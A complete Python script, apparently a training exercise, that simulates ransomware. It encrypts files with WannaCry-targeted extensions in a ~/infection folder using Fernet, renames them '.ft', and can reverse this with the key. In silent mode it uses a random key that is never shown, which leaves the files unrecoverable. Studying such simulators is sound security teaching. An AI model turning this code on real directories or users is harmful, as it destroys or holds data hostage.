#!/usr/bin/env python3
import os
import sys
import argparse
from pathlib import Path
from cryptography.fernet import Fernet
import base64
import hashlib

VERSION = "1.0.0"

WANNACRY_EXTENSIONS = [
    '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx', '.pst', '.ost',
    '.msg', '.eml', '.vsd', '.vsdx', '.txt', '.csv', '.rtf', '.123',
    '.wks', '.wk1', '.pdf', '.dwg', '.onetoc2', '.snt', '.jpeg', '.jpg',
    '.docb', '.docm', '.dot', '.dotm', '.dotx', '.xlsm', '.xlsb', '.xlw',
    '.xlt', '.xlm', '.xlc', '.xltx', '.xltm', '.pptm', '.pot', '.pps',
    '.ppsm', '.ppsx', '.ppam', '.potx', '.potm', '.edb', '.hwp', '.602',
    '.sxi', '.sti', '.sldx', '.sldm', '.sldm', '.vdi', '.vmdk', '.vmx',
    '.gpg', '.aes', '.ARC', '.PAQ', '.bz2', '.tbk', '.bak', '.tar',
    '.tgz', '.gz', '.7z', '.rar', '.zip', '.backup', '.iso', '.vcd',
    '.bmp', '.png', '.gif', '.raw', '.cgm', '.tif', '.tiff', '.nef',
    '.psd', '.ai', '.svg', '.djvu', '.m4u', '.m3u', '.mid', '.wma',
    '.flv', '.3g2', '.mkv', '.3gp', '.mp4', '.mov', '.avi', '.asf',
    '.mpeg', '.vob', '.mpg', '.wmv', '.fla', '.swf', '.wav', '.mp3',
    '.sh', '.class', '.jar', '.java', '.rb', '.asp', '.php', '.jsp',
    '.brd', '.sch', '.dch', '.dip', '.pl', '.vb', '.vbs', '.ps1',
    '.bat', '.cmd', '.js', '.asm', '.h', '.pas', '.cpp', '.c', '.cs',
    '.suo', '.sln', '.ldf', '.mdf', '.ibd', '.myi', '.myd', '.frm',
    '.odb', '.dbf', '.db', '.mdb', '.accdb', '.sql', '.sqlitedb',
    '.sqlite3', '.asc', '.lay6', '.lay', '.mml', '.sxm', '.otg',
    '.odg', '.uop', '.std', '.sxd', '.otp', '.odp', '.wb2', '.slk',
    '.dif', '.stc', '.sxc', '.ots', '.ods', '.3dm', '.max', '.3ds',
    '.uot', '.stw', '.sxw', '.ott', '.odt', '.pem', '.p12', '.csr',
    '.crt', '.key', '.pfx', '.der'
]


def derive_key_from_password(password):
    key = hashlib.sha256(password.encode()).digest()
    return base64.urlsafe_b64encode(key)


def get_infection_folder():
    home = Path.home()
    infection_path = home / "infection"
    return infection_path


def get_target_files(infection_path, silent=False):
    target_files = []
   
    if not infection_path.exists():
        if not silent:
            print(f"Error: Infection folder does not exist: {infection_path}")
        return target_files
   
    try:
        for file_path in infection_path.iterdir():
            if file_path.is_file():
                if file_path.suffix.lower() in WANNACRY_EXTENSIONS:
                    target_files.append(file_path)
    except PermissionError as e:
        if not silent:
            print(f"Error: Permission denied accessing {infection_path}: {e}")
    except Exception as e:
        if not silent:
            print(f"Error: Failed to list files in {infection_path}: {e}")
   
    return target_files


def encrypt_file(file_path, cipher, silent=False):
    try:
        if file_path.suffix == '.ft':
            if not silent:
                print(f"Skipping already encrypted file: {file_path}")
            return True
       
        with open(file_path, 'rb') as f:
            data = f.read()
       
        encrypted_data = cipher.encrypt(data)
       
        with open(file_path, 'wb') as f:
            f.write(encrypted_data)
       
        new_path = file_path.with_suffix(file_path.suffix + '.ft')
        file_path.rename(new_path)
       
        if not silent:
            print(f"Encrypted: {new_path}")
       
        return True
   
    except PermissionError as e:
        if not silent:
            print(f"Error: Permission denied for {file_path}: {e}")
        return False
    except Exception as e:
        if not silent:
            print(f"Error: Failed to encrypt {file_path}: {e}")
        return False


def decrypt_file(file_path, cipher, silent=False):
    try:
        if not file_path.suffix == '.ft':
            if not silent:
                print(f"Skipping non-encrypted file: {file_path}")
            return True
       
        with open(file_path, 'rb') as f:
            encrypted_data = f.read()
       
        try:
            decrypted_data = cipher.decrypt(encrypted_data)
        except Exception as e:
            if not silent:
                print(f"Error: Failed to decrypt {file_path} - Invalid key")
            return False
       
        with open(file_path, 'wb') as f:
            f.write(decrypted_data)
       
        original_name = file_path.stem
        new_path = file_path.with_name(original_name)
        file_path.rename(new_path)
       
        if not silent:
            print(f"Decrypted: {new_path}")
       
        return True
   
    except PermissionError as e:
        if not silent:
            print(f"Error: Permission denied for {file_path}: {e}")
        return False
    except Exception as e:
        if not silent:
            print(f"Error: Failed to decrypt {file_path}: {e}")
        return False


def encrypt_infection_folder(key, silent=False):
    infection_path = get_infection_folder()
   
    if not infection_path.exists():
        if not silent:
            print(f"Error: Infection folder does not exist: {infection_path}")
        return False
   
    fernet_key = derive_key_from_password(key)
    cipher = Fernet(fernet_key)
   
    target_files = get_target_files(infection_path, silent)
   
    if not target_files:
        if not silent:
            print("No target files found to encrypt.")
        return True
   
    success_count = 0
    for file_path in target_files:
        if encrypt_file(file_path, cipher, silent):
            success_count += 1
   
    if not silent:
        print(f"\nEncryption complete: {success_count}/{len(target_files)} files encrypted.")
   
    return True


def decrypt_infection_folder(key, silent=False):
    infection_path = get_infection_folder()
   
    if not infection_path.exists():
        if not silent:
            print(f"Error: Infection folder does not exist: {infection_path}")
        return False
   
    fernet_key = derive_key_from_password(key)
    cipher = Fernet(fernet_key)
   
    try:
        encrypted_files = [f for f in infection_path.iterdir() if f.is_file() and f.suffix == '.ft']
    except Exception as e:
        if not silent:
            print(f"Error: Failed to list files: {e}")
        return False
   
    if not encrypted_files:
        if not silent:
            print("No encrypted files found to decrypt.")
        return True
   
    success_count = 0
    for file_path in encrypted_files:
        if decrypt_file(file_path, cipher, silent):
            success_count += 1
   
    if not silent:
        print(f"\nDecryption complete: {success_count}/{len(encrypted_files)} files decrypted.")
   
    return True


def show_help():
    help_text = """
stockholm - Educational Ransomware Simulation

Usage:
    stockholm [OPTIONS]

Options:
    -h, --help              Show this help message
    -v, --version           Show program version
    -r, --reverse KEY       Reverse the infection using the encryption key
    -s, --silent            Silent mode - no output during operation

Description:
    This program simulates ransomware behavior for educational purposes.
    It encrypts files with Wannacry-targeted extensions in the ~/infection folder.
   
    The encryption key must be at least 16 characters long.
    Files are encrypted using Fernet (AES-128 in CBC mode).
    Encrypted files are renamed with the .ft extension.

Examples:
    stockholm
    stockholm -r "MySecretKey12345"
    stockholm -s

WARNING: This is for educational purposes only.
"""
    print(help_text)


def show_version():
    print(f"stockholm version {VERSION}")


def main():
    parser = argparse.ArgumentParser(add_help=False)
    parser.add_argument('-h', '--help', action='store_true')
    parser.add_argument('-v', '--version', action='store_true')
    parser.add_argument('-r', '--reverse', type=str, metavar='KEY')
    parser.add_argument('-s', '--silent', action='store_true')
   
    try:
        args = parser.parse_args()
    except SystemExit:
        return 1
   
    if args.help:
        show_help()
        return 0
   
    if args.version:
        show_version()
        return 0
   
    if args.reverse:
        key = args.reverse
        if len(key) < 16:
            if not args.silent:
                print("Error: Encryption key must be at least 16 characters long.")
            return 1
       
        try:
            decrypt_infection_folder(key, args.silent)
            return 0
        except Exception as e:
            if not args.silent:
                print(f"Error: Decryption failed: {e}")
            return 1
   
    if not args.silent:
        print("Stockholm Ransomware Simulator - Educational Purpose Only")
        print("=" * 60)
        print("\nThis will encrypt files in ~/infection folder.")
        key = input("Enter encryption key (min 16 characters): ")
    else:
        key = base64.urlsafe_b64encode(os.urandom(32)).decode()[:16]
   
    if len(key) < 16:
        if not args.silent:
            print("Error: Encryption key must be at least 16 characters long.")
        return 1
   
    try:
        encrypt_infection_folder(key, args.silent)
        if not args.silent:
            print(f"\nIMPORTANT: Save your encryption key to decrypt files later!")
            print(f"Key: {key}")
        return 0
    except Exception as e:
        if not args.silent:
            print(f"Error: Encryption failed: {e}")
        return 1


if __name__ == "__main__":
    sys.exit(main())
